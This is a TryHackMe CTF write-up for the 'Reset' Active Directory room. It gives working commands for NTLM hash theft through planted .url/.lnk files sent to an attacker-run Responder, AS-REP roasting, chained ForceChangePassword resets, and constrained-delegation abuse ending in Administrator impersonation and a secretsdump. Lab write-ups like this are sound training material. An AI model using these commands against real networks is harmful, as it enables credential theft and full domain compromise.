---
tags:
  - CTF
  - TryHackMe
  - writeup
  - active-directory
  - as-rep-roasting
  - bloodhound
  - constrained-delegation
  - impacket
  - kerberos
  - ntlm-theft
  - password-reset-abuse
  - windows
difficulty: Hard
platform: TryHackMe
date: 2026-03-25
status: Pwned ✅
flags:
  flag: THM{AUTOMATION_WILL_REPLACE_US}
  user: THM{AUTOMATION_WILL_REPLACE_US}
  root: THM{RE_RE_RE_SET_AND_DELEGATE}
---

# Reset — TryHackMe

## Summary
A Windows Domain Controller (`HayStack.thm.corp`, domain `thm.corp`). Anonymous SMB access with write permissions to a Data share. An automation account browses the share periodically. Chain: NTLM theft → AS-REP roasting → BloodHound → password reset chain → constrained delegation abuse → SYSTEM.

---

## Flags

| Flag | Value |
|---|---|
| User flag | `THM{AUTOMATION_WILL_REPLACE_US}` |
| Root flag | `THM{RE_RE_RE_SET_AND_DELEGATE}` |

---

## Enumeration
```bash
echo "<IP> HayStack.thm.corp thm.corp" >> /etc/hosts

nmap -p- -sCV --min-rate 1000 <IP>
# 53 DNS, 88 Kerberos, 139/445 SMB, 389/636 LDAP
# 3389 RDP, 5985 WinRM, 9389 .NET Message Framing
# Hostname: HAYSTACK, Domain: thm.corp → DC confirmed

# Enumerate SMB anonymously
nxc smb thm.corp -u '' -p '' --shares
# Data share: READ, WRITE (anonymous)
# Files in share change constantly — automation is active
```

> [!note] Writable Share + Automation = NTLM Theft
> Files changing constantly in a share means an automated user is browsing it. Write access lets you plant `.url` or `.lnk` files that force outbound SMB authentication to your Responder instance.

---

## Step 1 — NTLM Theft via Malicious .url File

Write permissions + automated user browsing = NTLM capture opportunity. `ntlm_theft` generates files that force authentication to an attacker-controlled server when opened or previewed.

```bash
# Generate theft files (the .url/.lnk variants are most reliable)
python3 ntlm_theft.py --generate all \
  --server <YOUR_IP> \
  --filename evil

# Start Responder on VPN interface
sudo responder -I tun0

# Upload files to Data share
smbclient //thm.corp/Data -N
smb: \> cd onboarding
smb: \> mput evil.*
```

Wait for the automation user to browse the share. Responder captures:

```
[SMB] NTLMv2 Hash captured for AUTOMATE::THM:<hash>
```

```bash
# Crack the NTLMv2 hash
hashcat -m 5600 automate.hash /usr/share/wordlists/rockyou.txt
# or: john automate.hash --wordlist=rockyou.txt
```

---

## Step 2 — WinRM as AUTOMATE → User Flag

```bash
evil-winrm -i <IP> -u AUTOMATE -p '<cracked_password>'

# User flag
type C:\Users\AUTOMATE\Desktop\flag.txt
# THM{AUTOMATION_WILL_REPLACE_US}
```

---

## Step 3 — RID Brute-force + AS-REP Roasting

```bash
# Enumerate domain users via RID brute-force (anonymous)
nxc smb thm.corp -u '' -p '' --rid-brute \
  | grep "SidTypeUser" \
  | awk -F '\\' '{print $2}' \
  | awk '{print $1}' > users.txt

# AS-REP Roast — find accounts with pre-auth disabled
impacket-GetNPUsers thm.corp/ \
  -dc-ip <IP> \
  -usersfile users.txt \
  -no-pass -request \
  -outputfile hashes.txt

# Crack hashes (mode 18200 for AS-REP)
hashcat -m 18200 hashes.txt /usr/share/wordlists/rockyou.txt
# Cracks: TABATHA_BRITT, ERNESTO_SILVA, LEANN_LONG
# TABATHA_BRITT password recovered
```

---

## Step 4 — BloodHound Enumeration as TABATHA_BRITT

```bash
bloodhound-python -u 'TABATHA_BRITT' -p '<password>' \
  --zip -dc HayStack.thm.corp \
  -c All -d thm.corp -ns <IP>
```

> [!tip] Run BloodHound Early
> The ForceChangePassword chain was four hops long. Without BloodHound, you would never find this path through manual enumeration. Run it as soon as you have any valid domain credentials.

BloodHound reveals a **password reset chain**:

```
TABATHA_BRITT → ForceChangePassword → SHAWNA_BRAY
SHAWNA_BRAY   → ForceChangePassword → CRUZ_HALL
CRUZ_HALL     → ForceChangePassword → DARLA_WINTERS
DARLA_WINTERS → AllowedToDelegate  → cifs/HayStack.thm.corp
```

---

## Step 5 — Password Reset Chain

Each `ForceChangePassword` right allows resetting a user's password without knowing the current one.

```bash
# Reset SHAWNA_BRAY's password
net rpc password SHAWNA_BRAY 'Password123!' \
  -U thm.corp/TABATHA_BRITT%'<password>' \
  -S <IP>

# Reset CRUZ_HALL's password  
net rpc password CRUZ_HALL 'Password123!' \
  -U thm.corp/SHAWNA_BRAY%'Password123!' \
  -S <IP>

# Reset DARLA_WINTERS's password
net rpc password DARLA_WINTERS 'Password123!' \
  -U thm.corp/CRUZ_HALL%'Password123!' \
  -S <IP>
```

---

## Step 6 — Constrained Delegation Abuse → Administrator

DARLA_WINTERS has **constrained delegation** rights for `cifs/HayStack.thm.corp`. This means she can request a Kerberos service ticket on behalf of any domain user — including Administrator — for that service.

```bash
> [!warning] Kerberos Clock Skew
> Kerberos has a 5-minute clock tolerance. If your attack box drifts from the DC, `getST.py` fails with a cryptic `KRB_AP_ERR_SKEW` error. Always run `sudo ntpdate <DC_IP>` before any Kerberos operation.

# Sync time with DC first (Kerberos is time-sensitive)
sudo ntpdate <IP>

# Request TGS impersonating Administrator via S4U2Proxy
getST.py -spn 'cifs/HayStack.thm.corp' \
  'thm.corp/DARLA_WINTERS:Password123!' \
  -impersonate 'Administrator' \
  -dc-ip <IP>
# Saves: Administrator@cifs_HayStack.thm.corp@THM.CORP.ccache

> [!important] Set KRB5CCNAME Before Using the Ticket
> The `.ccache` file must be referenced via the `KRB5CCNAME` environment variable. Without it, `wmiexec.py -k` will not find the ticket and authentication fails silently.

# Use the ticket
export KRB5CCNAME=Administrator@cifs_HayStack.thm.corp@THM.CORP.ccache

# Shell as Administrator
wmiexec.py thm.corp/Administrator@HayStack.thm.corp -k -no-pass

# Root flag
type C:\Users\Administrator\Desktop\flag.txt
# THM{RE_RE_RE_SET_AND_DELEGATE}

# Optional: dump all hashes
secretsdump.py -k -no-pass Administrator@HayStack.thm.corp
```

---

## Attack Chain Summary

```
Anonymous SMB (Data share write) 
  → ntlm_theft .url → Responder → AUTOMATE hash → crack
  → evil-winrm as AUTOMATE → user flag
  → RID brute-force → user list → AS-REP roast
  → TABATHA_BRITT cracked → BloodHound enumeration
  → ForceChangePassword chain: TABATHA → SHAWNA → CRUZ → DARLA
  → DARLA constrained delegation on cifs/HayStack
  → getST.py impersonate Administrator → wmiexec → root flag
```

---

## Key Concepts

**NTLM Theft via SMB Write**
If you can write files to a share that an authenticated user browses, `.url` and `.lnk` files will trigger outbound SMB authentication to any server you specify. Responder captures the NTLMv2 hash for offline cracking. No user interaction beyond browsing the share is required.

**AS-REP Roasting**
Accounts with Kerberos pre-authentication disabled will respond to AS-REQ requests with an encrypted TGT that can be cracked offline. Doesn't require any credentials — just a valid username list. Mode 18200 in hashcat.

**ForceChangePassword (DACL)**
This AD right allows resetting a user's password without knowing the current one. Commonly found in BloodHound on service accounts or over-privileged users. Chains of these rights create a lateral movement path without any exploitation — just password resets.

**Constrained Delegation (S4U2Proxy)**
A Windows Kerberos feature that lets a service account request tickets on behalf of other users, but only for specific SPNs. If you control an account with constrained delegation configured, `getST.py -impersonate Administrator` produces a valid TGS for any user you choose to any permitted service. Effectively: one compromised service account = impersonate any domain user to that service.

**Time Sync (Kerberos)**
Kerberos tickets have a 5-minute clock skew tolerance. If your Kali clock drifts from the DC, `getST.py` will fail with `KRB_AP_ERR_SKEW`. Always `ntpdate <DC_IP>` before running any Kerberos attacks.

---

## Tools

| Tool | Purpose |
|---|---|
| `ntlm_theft` | Generate NTLM-stealing files for SMB write abuse |
| `responder` | Capture NTLMv2 hashes from forced auth |
| `hashcat` / `john` | Crack NTLMv2 (mode 5600) and AS-REP (mode 18200) hashes |
| `evil-winrm` | WinRM shell |
| `bloodhound-python` | AD ACL and path enumeration |
| `net rpc password` | ForceChangePassword abuse without Mimikatz/Rubeus |
| `getST.py` (Impacket) | S4U2Proxy TGS for constrained delegation abuse |
| `wmiexec.py` (Impacket) | Shell via Kerberos ticket (Pass-the-Ticket) |

---

## Lessons Learned

1. **Writable SMB shares with automated users = NTLM theft surface.** Always check share permissions anonymously. Write access to any share an admin or automation account browses is a viable initial access path.

2. **BloodHound before lateral movement — always.** The ForceChangePassword chain was four hops long. Without BloodHound, you'd never find it through manual enumeration. Run it as soon as you have any valid domain credentials.

3. **ForceChangePassword chains are underappreciated.** Most resources focus on Kerberoasting and DCSync. Password reset rights are quieter, less monitored, and just as lethal when chained across multiple accounts.

4. **Constrained delegation is time-sensitive.** Clock drift breaks S4U2Proxy silently — the error message is cryptic. `ntpdate` before any Kerberos operation is a habit worth building.

5. **The user flag was in AUTOMATE's folder — the intended first-foothold account.** The root flag name `RE_RE_RE_SET_AND_DELEGATE` literally describes the chain: repeated password resets followed by delegation abuse. Room names and flag text often telegraph the intended technique.

---

## Tools Used

| Tool | Purpose |
|------|---------|
| `nmap` | Port scanning / service enumeration |
| `john` | Password hash cracking |
| `hashcat` | Password hash cracking |
| `evil-winrm` | WinRM shell |
| `BloodHound` | Active Directory attack path mapping |
| `Impacket` | AD / SMB exploitation |
| `netcat` | Reverse shell listener / networking |
| `Responder` | LLMNR/NBT-NS poisoning |
| `Rubeus` | Kerberos exploitation |
| `Mimikatz` | Credential extraction |
| `smbclient` | SMB share access |

---

*TryHackMe — Reset | Pwned*
